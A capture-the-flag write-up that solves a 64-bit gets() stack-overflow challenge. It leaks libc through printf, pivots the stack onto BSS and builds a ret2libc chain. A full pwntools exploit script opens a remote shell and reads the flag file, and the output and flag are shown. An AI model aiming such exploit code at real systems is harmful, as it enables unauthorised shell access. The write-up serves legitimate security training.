# Potal_gate — Pwn Write-up

| Information | Details |
|---|---|
| Event | N0v4CTF |
| Category | Pwn |
| Difficulty | Medium |
| Attachment | `challenge.zip` (`vuln`, `libc.so.6`, loader) |
| Flag format | `NVR{...}` |
| Author | HackAash |

## Summary

A 64-bit `gets()` stack overflow with No PIE and no canary, but **no `win()` and no `pop rdi` gadget** in the binary. The solve leaks libc through a controlled-`rbp` `printf("%s")` read, then pivots onto the writable BSS page to run a libc `system("/bin/sh")` chain.

## Solution

### Step 1: Recon

```bash
unzip challenge.zip && cd challenge
checksec --file=vuln
# No PIE, No canary, NX, Partial RELRO

objdump -d -M intel vuln | sed -n '/<portal_gate>:/,/^$/p'
```

`portal_gate()` is just:

```c
puts("Enter password to open the gate:");
gets(buf);                    // buf at rbp-0x30  -> 56-byte offset to RIP
printf("Password '%s' is incorrect!\n", buf);
```

Key facts:

- Offset to return address = `0x30 + 8 = 56`.
- `printf` reads `[rbp-0x30]`, so an overflow can set `rbp` and turn `printf` into an arbitrary read (it prints until a null byte).
- `ROPgadget` finds **no `pop rdi`** in the binary, so the first stage only gets an arbitrary write and a leak. `0x404018` is `setvbuf@got`; the writable page `0x404000-0x405000` is usable as scratch/stack.
- After the leak, libc supplies `pop rdi`, `pop rsp`, and `system`.

### Step 2: Exploit

The chain:

1. Overflow into the `gets` trampoline (`0x4011b1`) with `rbp = 0x404078`, so `gets` writes a fake frame at `0x404048`.
2. Use a `ret`-sled to raise `rsp` before calling the leak `printf` (BSS is only ~4 KB, and `printf` needs real stack room), then leak `setvbuf@got` with `rbp = 0x404048`.
3. A `leave; ret` gadget pivots to `0x404f30`; `pop rbp; ret` sets `rbp` so the next `gets` writes directly over its own return-address slot (`0x404f48`). That `gets` then returns into `pop rdi; /bin/sh; ret; system`.

```python
from pwn import *
import re, sys, time

context.arch = 'amd64'
context.log_level = 'info'

HOST, PORT = '34.87.191.188', 9001
libc = ELF('./challenge/libc.so.6', checksec=False)   # from challenge.zip

GETS_TRAMP = 0x4011b1     # lea rax,[rbp-0x30]; mov rdi,rax; call gets; ...
LEAK       = 0x4011c2     # printf("%s", rbp-0x30)
RET        = 0x40101a
LEAVE_RET  = 0x4011de
POP_RBP    = 0x40117d

OFF_SETVBUF = libc.symbols['setvbuf']   # GOT 0x404018
OFF_SYSTEM  = libc.symbols['system']
OFF_BINSH   = next(libc.search(b'/bin/sh'))
OFF_POPRDI  = 0x10f78b
OFF_RET     = 0x2882f

p = remote(HOST, PORT)
p.recvuntil(b'Enter password to open the gate:\n')

# stage 0: overflow portal_gate -> gets(0x404048)
p.sendline(b'A' * 0x30 + p64(0x404078) + p64(GETS_TRAMP))

# L1 is written at 0x404048
L1 = bytearray(b'\x00' * 0xF08)
L1[0x00:0x08] = p64(0x404f30)     # pivot target for leave;ret
L1[0x08:0x10] = p64(LEAVE_RET)
L1[0x30:0x38] = p64(0x404048)     # leak rbp: 0x404048-0x30 = setvbuf@got
for off in range(0x38, 0xEB0, 8):
    L1[off:off+8] = p64(RET)      # ret-sled to give printf a high stack
L1[0xEB0:0xEB8] = p64(LEAK)       # 0x404ef8
L1[0xEE8:0xEF0] = p64(0xdeadbeef) # [0x404f30]
L1[0xEF0:0xEF8] = p64(POP_RBP)    # [0x404f38]
L1[0xEF8:0xF00] = p64(0x404f78)   # [0x404f40] rbp -> gets dest 0x404f48
L1[0xF00:0xF08] = p64(GETS_TRAMP) # [0x404f48]
p.sendline(bytes(L1))

# collect until the leak line
data = p.recvuntil(b'is incorrect!\n', timeout=5)
while data.count(b'is incorrect!') < 3:
    chunk = p.recvuntil(b'is incorrect!\n', timeout=5)
    if not chunk:
        break
    data += chunk
leakb = re.findall(rb"Password '(.*?)' is incorrect!", data, re.S)[-1]
base = u64(leakb.ljust(8, b'\x00')) - OFF_SETVBUF
log.success('libc base = %#x' % base)
assert base & 0xfff == 0

pop_rdi = base + OFF_POPRDI
system  = base + OFF_SYSTEM
binsh   = base + OFF_BINSH
ret     = base + OFF_RET

# line2 overwrites gets' return slot at 0x404f48 and returns straight into the chain
p.sendline(p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system))
time.sleep(0.4)
p.sendline(b'echo SHELL_OK; id; cat /ctf/flag.txt')
time.sleep(1.0)
sys.stdout.buffer.write(p.recvrepeat(3))
p.close()
```

### Step 3: Run

```text
[+] libc base = 0x7f1a497f2000
SHELL_OK
uid=1001(ctf) gid=1001(ctf) groups=1001(ctf)
NVR{Re72LibC_1s_n0t_s0_E4syyyyy}
```

## Flag

```
NVR{Re72LibC_1s_n0t_s0_E4syyyyy}
```
